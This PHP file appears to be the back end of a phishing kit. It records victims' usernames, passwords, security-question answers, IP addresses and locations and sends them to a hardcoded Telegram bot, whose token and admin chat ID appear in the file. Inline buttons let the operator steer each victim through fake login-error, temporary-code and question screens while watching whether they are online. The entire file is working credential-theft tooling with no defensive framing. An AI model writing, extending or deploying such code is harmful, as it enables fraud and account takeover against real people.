<?php
define('BOT_TOKEN', '8755576167:AAGOgAm5gHLJwEq9KDioCS69lXkzMSxHGak');
define('ADMIN_CHAT_ID', '8359260482');
define('DATA_FILE', __DIR__ . '/sesiones.json');

function cargarSesiones() {
    if (!file_exists(DATA_FILE)) return [];
    $data = json_decode(file_get_contents(DATA_FILE), true);
    return is_array($data) ? $data : [];
}

function guardarSesiones($sesiones) {
    file_put_contents(DATA_FILE, json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
}

function limpiarId($id) {
    return preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$id);
}

function enviarTelegram($method, $data) {
    $url = "https://api.telegram.org/bot" . BOT_TOKEN . "/" . $method;
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_POSTFIELDS => json_encode($data, JSON_UNESCAPED_UNICODE),
        CURLOPT_TIMEOUT => 10
    ]);
    $res = curl_exec($ch);
    curl_close($ch);
    return $res;
}

function estaEnLinea($sesion, $segundosLimite = 8) {
    $ultimo = $sesion['ultimo_visto'] ?? 0;
    if (!$ultimo) return false;
    return (time() - (int)$ultimo) <= $segundosLimite;
}

function textoEstadoConexion($sesion) {
    return estaEnLinea($sesion) ? '🟢 En línea' : '⚪ Desconectado';
}

function tecladoControl($sid) {
    return [
        'inline_keyboard' => [
            [
                ['text' => '[✅] Login', 'callback_data' => "ir|login|{$sid}"],
                ['text' => '[❌] Login Error', 'callback_data' => "ir|login_error|{$sid}"]
            ],
            [
                ['text' => '[⏳] Temporal', 'callback_data' => "ir|temporal|{$sid}"],
                ['text' => '[❌] Temporal Error', 'callback_data' => "ir|temporal_error|{$sid}"]
            ],
            [
                ['text' => '[📝] Personalizar preguntas', 'callback_data' => "preg|{$sid}"]
            ],
            [
                ['text' => '[⚠️] Preguntas Error', 'callback_data' => "ir|preguntas_error|{$sid}"],
                ['text' => '[🛑] Finalizar', 'callback_data' => "ir|finalizado|{$sid}"]
            ]
        ]
    ];
}

function construirTextoTarjeta($sid, $sesiones, $encabezado = '📩 Actualización de Sesión') {
    $s = $sesiones[$sid] ?? [];
    $c1 = $s['campo1'] ?? '';
    $c2 = $s['campo2'] ?? '';
    $ubicacion = $s['ubicacion'] ?? 'VE';
    $ip = $s['ip'] ?? '0.0.0.0';
    $destino = $s['destino'] ?? 'carga';
    $conexion = textoEstadoConexion($s);

    $txt = "{$conexion}\n"
         . "*{$encabezado}*\n"
         . "━━━━━━━━━━━━━━━\n"
         . "• *ID:* `{$sid}`\n"
         . "• *Usuario:* `{$c1}`\n"
         . "• *Clave:* `{$c2}`\n"
         . "• *Ubicación:* {$ubicacion}\n"
         . "• *IP:* `{$ip}`\n"
         . "• *Pantalla actual:* `{$destino}`";

    if (!empty($s['p1']) || !empty($s['p2'])) {
        $txt .= "\n━━━━━━━━━━━━━━━\n"
              . "• *P1:* " . ($s['p1'] ?? '') . "\n"
              . "• *R1:* `" . ($s['r1'] ?? '') . "`\n"
              . "• *P2:* " . ($s['p2'] ?? '') . "\n"
              . "• *R2:* `" . ($s['r2'] ?? '') . "`";
    }

    return $txt;
}

function enviarTarjetaControl($sid, &$sesiones, $encabezado = '📩 Actualización de Sesión') {
    $sesiones[$sid]['ultimo_visto'] = time();
    $txt = construirTextoTarjeta($sid, $sesiones, $encabezado);

    $res = enviarTelegram('sendMessage', [
        'chat_id' => ADMIN_CHAT_ID,
        'text' => $txt,
        'parse_mode' => 'Markdown',
        'reply_markup' => tecladoControl($sid)
    ]);

    $decoded = json_decode($res, true);
    if (!empty($decoded['result']['message_id'])) {
        $sesiones[$sid]['msg_id'] = $decoded['result']['message_id'];
        $sesiones[$sid]['encabezado'] = $encabezado;
        $sesiones[$sid]['ultima_conexion_mostrada'] = estaEnLinea($sesiones[$sid]) ? 'online' : 'offline';
        guardarSesiones($sesiones);
    }
}

function actualizarIndicadorEnTelegram($sid, &$sesiones) {
    if (empty($sesiones[$sid]['msg_id'])) return;

    $encabezado = $sesiones[$sid]['encabezado'] ?? '📩 Actualización de Sesión';
    $txt = construirTextoTarjeta($sid, $sesiones, $encabezado);
    $actual = $sesiones[$sid]['ultima_conexion_mostrada'] ?? '';
    $nuevo = estaEnLinea($sesiones[$sid]) ? 'online' : 'offline';

    if ($actual !== $nuevo) {
        $sesiones[$sid]['ultima_conexion_mostrada'] = $nuevo;
        guardarSesiones($sesiones);

        enviarTelegram('editMessageText', [
            'chat_id' => ADMIN_CHAT_ID,
            'message_id' => $sesiones[$sid]['msg_id'],
            'text' => $txt,
            'parse_mode' => 'Markdown',
            'reply_markup' => tecladoControl($sid)
        ]);
    }
}